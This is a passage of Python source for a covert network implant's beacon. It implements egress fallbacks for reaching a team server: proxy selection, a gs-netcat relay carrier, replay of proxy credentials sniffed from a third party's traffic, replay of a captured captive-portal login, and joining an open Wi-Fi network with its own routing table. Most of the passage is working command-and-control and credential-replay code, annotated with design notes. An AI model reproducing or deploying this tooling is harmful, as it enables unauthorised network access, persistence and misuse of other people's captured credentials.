        own, and one verb cannot have two gates -- so this verb's gate is
        the discovered list, and the list is the only thing it selects
        from.
        """
        # Nothing but reading the argument happens before the gate: the
        # prohibition is consulted first so that it cannot be reached
        # around, and normalising the string here is what lets its refusal
        # name the value it was given rather than a `None` from a caller
        # that is not the dispatcher.
        target = (target or "").strip()
        if self._proxy_prohibited():
            return self._proxy_prohibition(
                "selecting %r as this implant's proxy" % target)
        if self._way_out_source:
            return self._way_out_off_path(
                "selecting %r as this implant's proxy" % target)
        if not target:
            return ("[error] 'egress proxy' takes an index or a URL from the "
                    "discovered list and was given %r; 'egress rediscover' "
                    "prints that list with its numbering" % target)

        # The last discovery, not a fresh one: an index an operator read
        # out of `rediscover` has to still mean the same candidate when
        # they send it, and a discovery in between can add or drop an
        # entry. A beacon that has never run one is the exception --
        # `_init_proxy` skips discovery at `mode: manual` and when an NTLM
        # relay came up -- because a refusal there would be a refusal for
        # a reason the operator cannot see.
        candidates = self._proxy.proxies
        discovered_now = False
        if not candidates:
            candidates = self._proxy.discover_all()
            discovered_now = True
        if not candidates:
            return ("[error] Nothing to select %r from: discovery found no "
                    "proxy on this host" % target)

        chosen = self._egress_proxy_named(target, candidates)
        if chosen is None:
            if target.isdecimal():
                return ("[error] There is no discovered proxy %s: the list "
                        "holds %d, numbered 1 to %d. 'egress rediscover' "
                        "prints it." % (target, len(candidates),
                                        len(candidates)))
            return ("[error] %r is not a proxy discovery found on this "
                    "host, and this verb selects only from that list. "
                    "What it holds:\n%s"
                    % (target, self._proxy.summary()))

        if chosen.get("is_pac"):
            # Refused for the reason `_init_proxy` filters these out
            # before it selects: a PAC file is a script that names
            # proxies, not a proxy. urllib takes `http://host/wpad.dat`
            # apart into a proxy host of `host/wpad.dat`, so the selection
            # would read as done and no request would ever leave -- the
            # one outcome this verb must not produce, since its whole
            # value is that an operator can tell what changed.
            return ("[error] %s is a PAC URL (%s), which names proxies "
                    "rather than being one, and nothing here can read it; "
                    "it cannot be selected"
                    % (chosen.get("url", target), chosen.get("source", "?")))

        # Written directly, as `_system_info` already reads it directly:
        # `ProxyDiscovery` sets this field from `select_working` and has no
        # setter, and a second way to spell "this is the active proxy"
        # would be a second thing to keep in step.
        self._proxy._active_proxy = chosen
        # A new session rather than the old one's `proxies` rewritten.
        # `_https_post` reads `_proxy_session` once into a local, so
        # swapping the object cannot change an opener a request is in the
        # middle of building; and the session being replaced carries a
        # cookie jar from a path that was not working.
        #
        # It replaces whatever the session held, including an NTLM relay's
        # local listener: on a build with `proxy.ntlm.enabled` the session
        # posts through `_NtlmProxyRelay`, and a selection here aims it at
        # an upstream proxy directly, which will very likely answer 407.
        # The verb honours the instruction it was given rather than
        # second-guessing it, and `proxyinfo` still reports the relay,
        # which is where an operator sees what they did.
        session = self._bound_session()
        self._proxy_session = session
        # **`trust_env` off, like its five siblings.** `get_urllib_proxies`
        # cannot answer empty from here -- the line above writes
        # `_active_proxy` and that reader returns a dict for any `chosen`
        # -- so the `or {}` is unreachable today. But this verb
        # *installs* the session it builds, for every later check-in, and
        # with `proxies` empty and `trust_env` true `_build_opener`
        # installs `urllib`'s default handler, which is `http_proxy` from
        # the environment. That is exactly how `_egress_portal` was wrong
        # twice, and an invariant holding by a property of a collaborator
        # rather than by the line that states it is what made both
        # rounds possible.
        #
        # A mutation that deletes this line **cannot be killed**, and
        # that is recorded here rather than engineered away, as three
        # other by-construction survivors on this branch are: with
        # `proxies` non-empty `_build_opener` never consults `trust_env`,
        # so the behaviour is identical with or without it. What the
        # test does pin is the property -- a session either names its
        # proxy or refuses the environment -- which is the thing a
        # seventh builder would break.
        session.trust_env = False
        session.proxies = self._proxy.get_urllib_proxies() or {}
        return ("Proxy selected: %s (%s)%s. Not a test of it: the next "
                "check-in through it is, and a leg that still fails reports "
                "as that leg failing"
                % (chosen.get("url", target), chosen.get("source", "?"),
                   ", discovered just now" if discovered_now else ""))

    def _egress_gsocket(self) -> str:
        """Bring the carrier up now, instead of waiting for the latch.

        Through `_gsocket_start` and nothing else: it is idempotent, it
        holds the restart delay and the latched binary problem, and a
        second place in this process that spawned a `gs-netcat` is exactly
        what `carrier.py` and `supervisor.py` each say about themselves
        not to be.
        """
        if not self.gsocket_enabled:
            # Answered here rather than by `_gsocket_start`, which returns
            # False for this case and three others. A build generated
            # before this leg existed, or one that ships it disabled, is
            # by far the likeliest reason an operator gets a refusal from
            # this verb, and "the carrier did not start" is not something
            # they can act on.
            return ("[error] This build has no gsocket leg to start: "
                    "gsocket_enabled is %r, so there is no carrier and "
                    "nothing was changed" % self.gsocket_enabled)
        running = self._gsocket_proc
        already = running is not None and running.poll() is None
        if not self._gsocket_start():
            return ("[error] The carrier did not start: %s"
                    % (self._gsocket_problem
                       or "nothing was latched, so it is the %ds restart "
                          "delay since the last start, or this host "
                          "refusing another process"
                          % self.gsocket_restart_delay_seconds))
        proc = self._gsocket_proc
        pid = proc.pid if proc is not None else 0
        # The third thing the radio rung's bind cannot reach, said where
        # the operator reads it: `gs-netcat` is a **child process**, and a
        # parent cannot bind its sockets. So a carrier started while the
        # rung holds a lease dials the relay network out of the tapped
        # port -- which may be exactly the port that is dead. Not refused:
        # a tapped port that is rate-limited or filtered for HTTPS can
        # still carry this, and the operator or the policy asked for it.
        # Said, because "Carrier started" on its own would read as
        # "started on the way out this implant just arranged".
        unbound = (" This carrier leaves by the tapped port, not by the "
                   "radio rung's lease at %s: a child process's sockets "
                   "cannot be bound from here."
                   % self._way_out_source) if self._way_out_source else ""
        if already:
            return ("Carrier already up: pid %d, forward on 127.0.0.1:%d.%s "
                    "Not a test of the leg: the next check-in through the "
                    "forward is"
                    % (pid, self.gsocket_local_port, unbound))
        return ("Carrier started: pid %d, forward on 127.0.0.1:%d.%s Not a "
                "test of the leg: the next check-in through the forward is"
                % (pid, self.gsocket_local_port, unbound))

    # ── Rung 2: borrow what the host proves works ──
    #
    # Two verbs the tap made possible. Both read `way_out_borrow.json`,
    # which the scout writes 0600 and which is the only file here that can
    # carry a secret -- which is why it is not the document the beacon
    # reads every cycle. Neither tests its own result.

    def _way_out_off_path(self, what: str) -> str:
        """Refuse a tapped-network move while the radio holds a lease.

        The backstop under `_way_out_allows`' own refusal, for the
        operator who types the verb by hand. Both exist because the
        decider's path and the tasking path reach these verbs separately,
        and round six's fix closed only one of the three doors into them.
        """
        return ("[error] Not %s: this implant is on its own radio at %s, "
                "and a proxy, a credential or a portal the tap found is at "
                "an address on the network this implant has left. Roll the "
                "radio rung back first if the tapped port is the way out. "
                "Nothing was changed." % (what, self._way_out_source))

    def _egress_borrow(self, what: str) -> Tuple[Optional[dict], str]:
        """The scout's private half, or a refusal naming what is missing.

        **Not while the radio rung holds a lease.** Everything in that
        file is a fact about the *tapped* network -- a proxy at an
        RFC1918 address on the host's segment, a portal at one -- and an
        implant on its own radio is not on that network any more. Round
        five stopped `_way_out_bind` from carrying a borrowed proxy onto
        the radio; this is the same defect reached from the other side,
        which is that nothing stopped a `credential` rule from putting
        one there *afterwards*. Rung 2 crosses at hour 1 and the window
        closes only when a leg **delivers**, so a radio that associates
        and still cannot reach the team server leaves the candidate walk
        running every cycle with rung 2 at the top of it: the ordinary
        climb, not a corner.

        The harm is not only a wasted attempt. An open guest SSID hands
        out the same private space, so anything answering at that
        address would be offered a third party's
        `Proxy-Authorization` -- the one thing `_HttpSession.headers`'
        own comment says must not leave the device.
        """
        if self._way_out_source:
            return None, self._way_out_off_path("borrowing %s" % what)
        if not self._way_out_state_dir:
            return None, ("[error] Not borrowing %s: c2.way_out is off on "
                          "this build, so no scout is watching the tapped "
                          "port and there is nothing to borrow. Nothing was "
                          "changed." % what)
        loaded = self._way_out_read(_WAY_OUT_BORROW_NAME,
                                    _WAY_OUT_BORROW_VERSION)
        if loaded is None:
            return None, ("[error] Not borrowing %s: the scout's %s is "
                          "missing, unreadable, or of a version this "
                          "implant does not know. Nothing was changed."
                          % (what, _WAY_OUT_BORROW_NAME))
        # **And not from a previous outage.** The scout removes this file
        # when a window closes, so a borrow file older than the open
        # window means the scout died -- in an earlier outage, with its
        # capture still on the disk. Replaying a third party's credential
        # that this implant has no current evidence for is the one thing
        # the quiet rung should not do on a guess, and the operator's own
        # `egress credential` is still there for somebody who decides
        # otherwise.
        #
        # The window's own stamp and not a configured age: a scout that is
        # alive rewrites this file every publish, so "written before this
        # window opened" is exact, needs no second freshness rule beside
        # `document_max_age_seconds`, and leaves rung 2 working for the
        # whole of an outage the scout died in the middle of. A file with
        # no stamp at all is a scout older than the field and is believed,
        # for the reason `wanted()` believes a window with no `touched`.
        written = loaded.get("written")
        state = self._way_out_read(_WAY_OUT_STATE_NAME,
                                   _WAY_OUT_STATE_VERSION) or {}
        opened = self._way_out_stamp(state.get("opened"))
        stamped = self._way_out_stamp(written)
        if stamped is not None and opened is not None and stamped < opened:
            return None, ("[error] Not borrowing %s: the scout's %s was "
                          "written %.0f s before this stuck window opened, "
                          "so it is a previous outage's capture and the "
                          "scout that took it is no longer publishing. "
                          "Nothing was changed."
                          % (what, _WAY_OUT_BORROW_NAME, opened - stamped))
        return loaded, ""

    @staticmethod
    def _borrowable_credentials(borrow: dict) -> List[dict]:
        """The captured credentials that carry a password, in order.

        One owner, because two places ask: the verb, which selects from
        it, and `_egress_nothing_to_work_on`, which declines the cycle
        when it is empty rather than spending an attempt of the window's
        budget on a refusal nothing can change. An NTLM or Negotiate
        header is a challenge-response and carries no password.

        Shape-checked for the reason `_radio_seen_ssids` is: this is a
        different process's JSON, it is reached from the decline --
        `_egress_task`, outside the `try` `_egress_act` wraps
        `_exec_egress` in -- and `_beacon_loop` is a bare thread target,
        so a `credentials` that is a scalar would have cost the implant
        its loop rather than one attempt.

        **`kind` is required because the verb reads it**, in the sentence
        it answers with once the proxy and the header are installed. It
        was not, so an entry with a password and no `kind` was borrowed
        -- session proxied, `Proxy-Authorization` set -- and *then* the
        verb raised `KeyError`, which the decider reports as a failed
        attempt. The owner of "usable" owns the whole shape the verb
        consumes, or the two disagree about a credential belonging to a
        third party.
        """
        entries = borrow.get("credentials")
        if not isinstance(entries, list):
            return []
        return [entry for entry in entries
                if isinstance(entry, dict) and entry.get("secret")
                and entry.get("user") and entry.get("where")
                and entry.get("kind")
                and _way_out_on_this_network(entry.get("where"))]

    @staticmethod
    def _replayable_portal(borrow: dict) -> Optional[dict]:
        """The portal request the rung can replay, or None. One owner.

        **And the host is checked here as well as by the scout.** The
        scout refuses a redirect to anything but a private address or a
        name, and this file checked only the `http://` prefix -- so the
        one guard on where rung 2 sends a request lived in the process
        that does not send it, over a file in a directory this project's
        own threat model says a local attacker may win. A planted borrow
        file bought one arbitrary POST, with an arbitrary body, to any
        host it named.

        **The host is read with `urlsplit`**, which is the reader urllib
        itself uses, because slicing the authority off at the first `/`
        asked about a different string than the one the request would go
        to: an authority ends at `?` and `#` as well, so
        `http://8.8.8.8?x=/y` left `8.8.8.8?x=` for the guard to read --
        not a dotted quad, so "a name", so allowed -- while the POST
        went to 8.8.8.8. Measured. Userinfo is refused outright rather
        than parsed: no captive portal redirect carries one.
        """
        portal = borrow.get("portal")
        if not isinstance(portal, dict):
            return None
        url = portal.get("url")
        if (not isinstance(url, str) or not url.startswith("http://")
                or not isinstance(portal.get("body"), str)):
            return None
        try:
            parsed = urllib.parse.urlsplit(url)
            host, userinfo = parsed.hostname, parsed.username
        except ValueError:
            # A malformed IPv6 authority. urllib would refuse it too, but
            # after this verb had decided it was replayable.
            return None
        if userinfo is not None or not host:
            return None
        if not _way_out_on_this_network(host):
            return None
        return portal

    def _egress_credential(self, target: str) -> str:
        """Borrow a credential the host handed over in the clear.

        What it changes: the proxy this implant posts through, and the
        account it authenticates as. That is the answer to a `407` -- the
        one failure class the rescue record carries that nothing in this
        implant could previously act on.

        **The secret is never printed.** The answer names the account and
        the proxy, because that is what an operator needs to recognise what
        the implant did and what may lock out.
        """
        if self._proxy_prohibited():
            return self._proxy_prohibition(
                "borrowing a credential the tap captured")
        borrow, refusal = self._egress_borrow("a credential")
        if borrow is None:
            return refusal
        entries = [entry for entry in (borrow.get("credentials") or [])
                   if isinstance(entry, dict)]
        usable = self._borrowable_credentials(borrow)
        if not usable:
            # Said as what it is, and **what is missing** rather than one
            # guess at it: the usual reason is that an NTLM or Negotiate
            # header is a challenge-response carrying no password, so a
            # verb that selected one would spend an attempt on an empty
            # secret -- but the owner requires four fields, and naming the
            # password for all four sent a reader to the scout's capture
            # when the answer was a malformed document.
            kinds = sorted({str(entry.get("kind", "?")) for entry in entries})
            return ("[error] Not borrowing a credential: the scout has "
                    "captured %d, none of them usable%s. One is usable when "
                    "it carries all four of a kind, an account, a password "
                    "and the proxy it was sent to, and that proxy is on "
                    "this network%s. Nothing was changed."
                    % (len(entries),
                       " (" + ", ".join(kinds) + ")" if kinds else "",
                       "; a proxy-NTLM or proxy-Negotiate header is a "
                       "challenge-response and carries no password"))

        chosen = self._egress_credential_named(target, usable)
        if chosen is None:
            if target.isdecimal():
                return ("[error] There is no usable credential %s: the scout "
                        "has %d, numbered 1 to %d."
                        % (target, len(usable), len(usable)))
            return ("[error] %r is not an account the scout captured, "
                    "and this verb selects only from what it did. "
                    "Nothing was changed." % target)

        # The proxy as a bare URL, and the credential as a header.
        #
        # **Not userinfo in the URL**, which is where this first put it:
        # `_system_info` reports the active proxy to the team server on
        # every check-in and `_exec_proxyinfo` prints it, so a password in
        # the URL was persisted in the server's database and rendered in
        # its panel. The credential belongs to a third party and was
        # captured from their traffic; it does not leave the device.
        url = "http://%s" % chosen["where"]
        token = base64.b64encode(
            ("%s:%s" % (chosen["user"], chosen["secret"]))
            .encode("utf-8")).decode()
        # A new session rather than the old one's `proxies` rewritten, for
        # the reason `_egress_select_proxy` gives: `_https_post` reads
        # `_proxy_session` once into a local, so swapping the object cannot
        # change an opener a request is in the middle of building.
        session = self._bound_session()
        self._proxy_session = session
        session.proxies = {"http": url, "https": url}
        session.headers["Proxy-Authorization"] = "Basic " + token
        # **The account is not named**, which is this file's own rule
        # three screens down: "There is no length at which printing
        # untrusted text is safe; the fix is not to print it." A user
        # name is shaped by a third party's traffic, and `_egress_act`
        # writes this answer onto the append-only trail as `outcome` --
        # the artefact nothing removes and the operator page says to
        # read first. Measured before: one `Proxy-Authorization` header
        # off the wire gave a 40,185-character trail line naming the
        # account verbatim. The kind and the proxy are what an operator
        # acts on, and the proxy is what this implant dials.
        return ("Credential borrowed: this implant now posts through %s "
                "(%s, seen by the scout on the tapped port; the account is "
                "in the borrow file and not on this line). Not a test of "
                "it: the next check-in through that proxy is"
                % (chosen["where"], chosen["kind"]))

    def _egress_portal(self) -> str:
        """Answer a captive portal the way the host answered it.

        One request, replaying exactly what the scout saw the host send and
        get past. It reports the status it got and nothing more: a portal
        that answers 200 has not proved this implant can reach the team
        server, and the next check-in is what does.
        """
        borrow, refusal = self._egress_borrow("a captive portal's answer")
        if borrow is None:
            return refusal
        portal = self._replayable_portal(borrow)
        if portal is None:
            # **The shape, never the body.** `borrow["portal"]["body"]`
            # is the host's captive-portal login form **verbatim** --
            # the username and password a user typed, taken off the
            # wire -- and this printed the whole record with `%r`. A
            # verb's answer is the task result: it reaches the team
            # server's database and panel, and on the decider's path
            # `_egress_act` writes it onto `way_out_trail.jsonl` as
            # `outcome`. `Scout._forget` deletes the borrow file when a
            # window closes precisely so no captured password is left
            # on the disk; this copied one into the append-only trail,
            # which nothing ever removes and which the operator page
            # tells the operator to read first.
            #
            # Both siblings already had it right: the credential
            # refusal above prints kinds and a count, and
            # `_egress_nothing_to_work_on`'s portal decline is a fixed
            # sentence with no document in it. This is the third.
            shape = "nothing"
            if isinstance(borrow.get("portal"), dict):
                # **The field names this verb knows, and a count of the
                # rest.** Not the keys themselves: a key comes from a
                # document a third party's traffic shaped, so it *is*
                # attacker-controlled text -- measured, a borrow record
                # whose key was `user=alice&password=…` printed that
                # credential in full, and truncating the key to 40
                # characters does not help because the secret is
                # shorter than that. There is no length at which
                # printing untrusted text is safe; the fix is not to
                # print it.
                #
                # Also bounded in count by construction: measured, a
                # dict of 10 000 keys produced an 80 kB answer and one
                # 50 000-character key a 50 kB one, onto the
                # append-only trail as `outcome`, on a drop box.
                known = [name for name in ("url", "body", "content_type")
                         if name in borrow["portal"]]
                other = len(borrow["portal"]) - len(known)
                parts = list(known)
                if other:
                    parts.append("%d field(s) this verb does not know"
                                 % other)
                shape = "a record with %s" % (", ".join(parts)
                                              or "no fields")
                where = borrow["portal"].get("url")
                if isinstance(where, str) and where:
                    # **Rebuilt from the parts, not trimmed.** Stripping
                    # `?` and `#` left the **userinfo** in, and this
                    # branch is reached *because* of it:
                    # `_replayable_portal` refuses a URL with any, so
                    # the one record whose URL carries
                    # `user:password@` is exactly the one whose URL got
                    # printed. Measured -- the answer read
                    # `for http://alice:S3cr3t-Pa55@portal.corp/login`.
                    # A verb's answer is the task result: it reaches the
                    # team server's database and panel, and on the
                    # decider's path `_egress_act` writes it onto the
                    # trail, which nothing ever removes and where
                    # `docs/WAY_OUT.md` promises no password.
                    #
                    # So: scheme, host, port and path, each from
                    # `urlsplit`, which is what `_replayable_portal`
                    # already parses with.
                    try:
                        parts = urllib.parse.urlsplit(where)
                        host = parts.hostname or ""
                        if parts.port:
                            host = "%s:%d" % (host, parts.port)
                        trimmed = "%s://%s%s" % (parts.scheme or "?", host,
                                                 parts.path)
                    except (ValueError, UnicodeError):
                        trimmed = "a url this verb could not parse"
                    shape += " for %s" % trimmed[:200]
            elif borrow.get("portal") is not None:
                shape = "a %s" % type(borrow["portal"]).__name__
            return ("[error] Not answering a captive portal: the scout has "
                    "not seen the host get past one, or its record of it is "
                    "%s, which this verb cannot replay. Nothing was "
                    "changed." % (shape,))
        url = portal.get("url")
        body = portal.get("body")
        content_type = portal.get("content_type") or \
            "application/x-www-form-urlencoded"
        # **A fresh session, never the active one.** This read
        # `self._proxy_session or ...`, so on any build whose session
        # already carries proxies -- `proxy.mode: auto` after discovery
        # found one, and every `proxy.ntlm` build from boot, whose relay
        # listener `_way_out_bind` goes out of its way to keep -- the
        # replay went **through the proxy**, with a third party's
        # `Proxy-Authorization` on it, and the 200 it reported came from
        # the proxy rather than from the portal. Measured end to end
        # against a listener: `POST http://portal.lan/login` arrived at
        # 127.0.0.1 with `proxy_auth` set, `portal.lan` was never asked,
        # and this verb answered "Captive portal answered at
        # http://portal.lan/login, as the host answered it" -- which
        # goes on the trail verbatim.
        #
        # The host sent that form **direct**, on port 80, to a private
        # address: that is how the scout saw it at all. Through a proxy
        # it is a different request, to a different peer, with an
        # absolute-URI request line. `_bound_session` is the reader for
        # "switching the path out" and its own docstring names this
        # caller and says why the headers must not come along; it keeps
        # the one field that has to survive a path switch, which is the
        # radio rung's source bind.
        #
        # **And `trust_env` off, which is the same defect in the
        # environment.** A fresh `_HttpSession` starts with `trust_env =
        # True`, and `_build_opener` appends a `ProxyHandler` only when
        # `self.proxies` is set *or* `trust_env` is off -- so with
        # neither, `urllib.request.build_opener` installs the default
        # one, which is `getproxies()`, which is `http_proxy` from this
        # process's environment. Measured on Linux against two
        # listeners: with `http_proxy` set, the replay arrived at the
        # *proxy* as `POST http://<the portal>/login HTTP/1.1` carrying
        # `Proxy-Authorization: Basic <corp\alice:s3cret>`, and this
        # verb answered "Captive portal answered at <the portal>, as the
        # host answered it". The same wrong peer, the same absolute-URI
        # line, the same borrowed credential -- reached through the
        # other door, after the session one was shut.
        #
        # `_post_direct` and `_way_out_bind` turn it off for this exact
        # reason and say so; `software/scout/model.py` names the
        # mechanism and points at this field by name. Five of the six
        # fresh-session builders had it and this one did not.
        session = self._bound_session()
        session.trust_env = False
        try:
            response = session.post_raw(
                url, body.encode("utf-8"),
                {"Content-Type": content_type}, timeout=20)
        except Exception as exc:
            return ("[error] The captive portal at %s could not be answered: "
                    "%s. Nothing was changed." % (url, exc))
        return ("Captive portal answered at %s, as the host answered it; it "
                "replied %d. Not a test of the way out: the next check-in is"
                % (url, response.status_code))

    # ── Rung 3: the implant's own radio ──
    #
    # An open SSID, which leaves the tapped port altogether. Three bounds,
    # and each is in the code below rather than in a comment: the **onboard**
    # radio only, because a USB adapter is refused on the 13 W power budget
    # (`hardware/OPEN_QUESTIONS.md:184`); a **deadline per command**, and
    # not a time box on the association -- nothing here disassociates on a
    # timer, the only `iw ... disconnect` is in the rollback, and
    # `docs/WAY_OUT.md` withdraws the design's "time-boxed" claim rather
    # than repeating it; and
    # a **scoped** route -- a table of its own plus a source rule -- so that
    # this never becomes the host's default route. An implant that stranded
    # itself off the path it still has is the predecessor design's hardest
    # anti-goal, which is why a failure rolls back every command it ran.

    # Its own routing table and nothing else's. 100 because the kernel's own
    # names stop at 255 and local/main/default occupy 255/254/253.
    _RADIO_TABLE = "100"
    # And its own rule **priority**, which is what makes "nothing else's"
    # true rather than hoped for. The rollback asks the kernel which
    # addresses this rung installed, and it asked "which addresses have a
    # rule into table 100" -- but 100 is the number every Linux
    # policy-routing document uses as its example, nothing reserves it,
    # and an operator who had `ip rule add from <their address> table
    # 100` on the radio had it deleted by a rollback whose sentence says
    # it undid only its own steps. That is the `addr flush` this rung
    # refuses, by another route. A rule added with an explicit `pref` is
    # a rule this rung can ask for by name: `ip rule show table 100 pref
    # 29999` lists ours and not theirs -- measured, including on a host
    # where something has *named* table 100 in `rt_tables.d`, which is
    # the other half of the same finding. A rule added with no `pref`
    # lands one below the lowest in use (29998 beside ours, measured), so
    # the operator's own additions stay out of this number too; and two
    # of this rung's own addresses may share it, which `ip rule add`
    # allows for different selectors and refuses for an identical rule.
    _RADIO_RULE_PREF = "29999"
    # The association and the lease, each in seconds. Short on purpose: this
    # runs on the beacon thread, and a `dhclient` that never returned would
    # cost the implant its loop.
    _RADIO_TIMEOUT = 30
    # **The commands that do not wait on a network**, which is every
    # `ip` this rung runs: the kernel answers them from its own tables,
    # so 30 s is a deadline for a hang and not for a slow answer.
    # `_radio_run` applies this by command name rather than per call
    # site -- see there for the measurement and for what the teardown's
    # worst case was before it.
    _RADIO_KERNEL_TIMEOUT = 5

    @classmethod
    def _radio_deadline(cls, argv: List[str]) -> int:
        """How long one of this rung's commands may take.

        One reader, because the test fixture's fake `_radio_run`
        replaces the real one and so cannot see a rule written inside
        it: a fake with its own default is a fake that models the
        opposite of the code, which is the root of four of this
        branch's defects. The fixture asks this.

        **The basename**, because on this platform `dhclient` and `iw`
        live in `/usr/sbin` and nowhere else -- which is why the unit
        files carry a `PATH` naming it. Every call site passes a bare
        name today, so nothing is broken; but anyone writing
        `/usr/sbin/dhclient` would silently drop the DHCP deadline from
        30 s to 5 s, and the failure would read as "DHCP on wlan0
        failed" rather than "we did not wait for it". A deadline keyed
        on a spelling is a deadline that changes when someone makes a
        path explicit.
        """
        head = argv[0].rsplit("/", 1)[-1] if argv else ""
        return (cls._RADIO_TIMEOUT if head in ("dhclient", "iw")
                else cls._RADIO_KERNEL_TIMEOUT)

    def _radio_run(self, argv: List[str]):
        """One command, as `(returncode, output)`. Never raises.

        The seam the radio rung is tested through, and the shape
        `nac_bypass.py` already runs its own `ebtables` and `ip` with.

        **The deadline comes from the command**, because only two of
        this rung's commands wait on anything outside the kernel:
        `dhclient`, which talks to a DHCP server, and `iw`, which talks
        to a driver. Every `ip` here reads or writes a kernel table and
        answers in milliseconds -- measured under 32 competing netlink
        readers and CPU spinners, worst case 0.095 s for `ip rule del`
        and 0.058 s for `ip addr del`.

        That matters because the *teardown's* worst case is the sum of
        these deadlines and `raccoon-implant.service`'s
        `TimeoutStopSec` has to bound it: at 30 s each the rollback was
        eleven commands plus two per address, 340 + 10N seconds, which
        passes a 600 s budget shared with two other components at
        **sixteen** addresses. Two call sites had already been given the
        short deadline by name; this is the same ruling as a rule rather
        than a third exception, which is the species this review keeps
        finding. The unit file carries the measured figure, which is
        125 + 10N -- see there, and `_radio_deadline` for the rule.

        **And there is no `timeout` parameter.** There was one, and its
        docstring said "the install's `dhclient -1` passes its own, and
        a test passes `timeout` to drive the refusal path" -- both false
        for every one of the sixteen call sites and for every test, so
        `if timeout is None:` could be replaced by `if True:` without
        any test noticing. A parameter no caller uses, defended by a
        sentence naming callers that do not exist, is two of this
        review's species at once. `_radio_deadline` is the only source
        of a deadline here now.
        """
        timeout = self._radio_deadline(argv)
        try:
            done = subprocess.run(argv, capture_output=True, text=True,
                                  timeout=timeout)
        except (OSError, subprocess.SubprocessError) as exc:
            return 1, str(exc)
        return done.returncode, (done.stdout or "") + (done.stderr or "")

    def _radio_iface(self) -> Tuple[Optional[str], str]:
        """The onboard wireless interface, or None and why not.

        USB is refused rather than preferred, and the reason is the power
        budget rather than tidiness: 802.3af gives this device about 13 W
        and it is already bridging and capturing. Raspberry Pi's own note
        on that class of HAT says it is not quite enough to power the
        hungriest USB peripherals at the same time, and
        `hardware/OPEN_QUESTIONS.md` adds: this board is that case.
        """
        usb = []
        try:
            names = sorted(os.listdir(_SYSFS_NET))
        except OSError as exc:
            return None, "the interface list could not be read: %s" % exc
        for name in names:
            iface = os.path.join(_SYSFS_NET, name)
            if not os.path.exists(os.path.join(iface, "wireless")):
                continue
            device = os.path.realpath(os.path.join(iface, "device"))
            if "usb" in device.lower():
                usb.append(name)
                continue
            return name, ""
        if usb:
            return None, ("%s is a USB adapter and the 13 W PoE budget "
                          "refuses one: this device is already bridging and "
                          "capturing on it" % ", ".join(usb))
        return None, "no wireless interface on this host"

    @staticmethod
    def _radio_seen_ssids(document: dict) -> List[dict]:
        """Every SSID the scout's document names, in its order.

        Shape-checked like `_way_out_absorb_flags`, the other owner of
        this field, and for a reason that only became true when this was
        extracted: it used to run inside `_egress_radio`, reached through
        `_exec_egress`, which `_egress_act` wraps in a `try`. It now also
        runs from `_egress_nothing_to_work_on` -> `_egress_task` ->
        `_egress_act`, **outside** that `try`, and `_beacon_loop` is a
        bare thread target with no guard -- so a `tap` of the wrong shape
        would have cost the implant its loop, which is the access.
        """
        tap = document.get("tap")
        if not isinstance(tap, dict):
            return []
        names = tap.get("ssids")
        if not isinstance(names, list):
            return []
        return [entry for entry in names
                if isinstance(entry, dict) and entry.get("ssid")]

    def _radio_open_ssids(self, document: dict) -> List[str]:
        """The open ones, which are the only ones this rung may take.

        One owner, because two places ask: the verb, which associates
        with the first of them, and `_egress_nothing_to_work_on`, which
        declines the cycle when there are none rather than spending an
        attempt of the window's budget. On a corporate floor every SSID
        carries the Privacy bit, so "none open" is the ordinary case and
        it was costing the whole budget every window.
        """
        return [entry["ssid"] for entry in self._radio_seen_ssids(document)
                if entry.get("open")]

    def _egress_radio(self, target: str) -> str:
        """Associate with an open SSID and route this implant's own traffic.

        The SSIDs come from the scout's document -- the radio is the scout's
        to scan, and a beacon that scanned for itself would be a second
        reader of the same hardware. Without a fresh document there is
        nothing to associate with and the verb declines.
        """
        iface, problem = self._radio_iface()
        if iface is None:
            return ("[error] Not using this implant's own radio: %s. Nothing "
                    "was changed." % problem)
        document = self._way_out_document()
        if document is None:
            return ("[error] Not using this implant's own radio: there is no "
                    "fresh scout document, so no SSID has been seen. "
                    "Nothing was changed.")
        seen = self._radio_seen_ssids(document)
        openly = self._radio_open_ssids(document)
        if target:
            if target not in openly:
                return ("[error] %r is not an SSID the scout saw open: it "
                        "saw %s. This verb associates with an open network "
                        "only -- there is no credential here for a closed "
                        "one. Nothing was changed."
                        % (target, ", ".join(
                            "%s (%s)" % (e["ssid"],
                                         "open" if e.get("open") else "closed")
                            for e in seen) or "none"))
            ssid = target
        elif openly:
            ssid = openly[0]
        else:
            return ("[error] Not using this implant's own radio: the scout "
                    "saw %s and none of them open. Nothing was changed."
                    % (", ".join(entry["ssid"] for entry in seen) or "no "
                       "SSID at all"))

        def step(argv):
            code, output = self._radio_run(argv)
            if code != 0:
                return output or ("%s exited %d" % (argv[0], code))
            return ""

        # **Was it already up?** The rollback downs this interface, and
        # it used to do so whatever the rung found -- so one failed
        # attempt left the radio down, the scout's `iw dev <iface> scan`
        # answers nothing on a down interface, and the gate then declines
        # `radio` for "no open SSID" before the verb that would bring it
        # up again ever runs. Rung 3 was gone for the rest of the
        # deployment, including after rung 4 burned the port, which round
        # nine ruled is exactly when it is the only thing left. And an
        # interface this rung never raised may be carrying an operator's
        # own management address, which this verb's own comment posits.
        #
        # **The flag is kept once it is true**, because this reading is
        # made once per attempt and a repeat of the rung is the ordinary
        # case -- no verb tests its own result. Recomputed from scratch,
        # the second attempt found the interface up (its own first
        # attempt raised it), so the rollback left the radio up and said
        # "as this rung found it" with `rolled` true: measured on a real
        # kernel with every command succeeding. It is cleared where it
        # becomes false, which is the rollback that actually downs the
        # interface.
        self._radio_raised = (self._radio_raised
                              or not self._radio_is_up(iface))
        failure = step(["ip", "link", "set", iface, "up"])
        if failure:
            return self._radio_rollback(
                iface, None, "%s could not be brought up: %s"
                % (iface, failure))

        failure = step(["iw", "dev", iface, "connect", ssid])
        if failure:
            return self._radio_rollback(
                iface, None, "the association with %r failed: %s"
                % (ssid, failure))

        # Under the state directory and nowhere else: a lease names the
        # host's own network, and `_egress_radio` is unreachable without
        # `c2.way_out`, so there is no case needing a `/tmp` fallback --
        # which is the one place this design refuses to put a file.
        lease = self._way_out_path(_WAY_OUT_RADIO_LEASE_NAME)
        # `-1` is one attempt and then give up, and `-sf /bin/true` is the
        # whole point: dhclient's default script installs a **default
        # route**, which is the one thing this rung may never do.
        # `-pf` as well, for the reason the constant gives: the default
        # pid file is shared with rung 4's client, and a release reads it
        # to find the client to end.
        #
        # **And the previous attempt's client is released first.**
        # `dhclient` overwrites a pid file rather than refusing to start
        # beside a live client, so a repeat of this rung -- which the
        # page calls the ordinary case -- left the earlier daemon running
        # with nothing on the device naming it any more: one orphan per
        # attempt, renewing on the guest SSID for the life of the device,
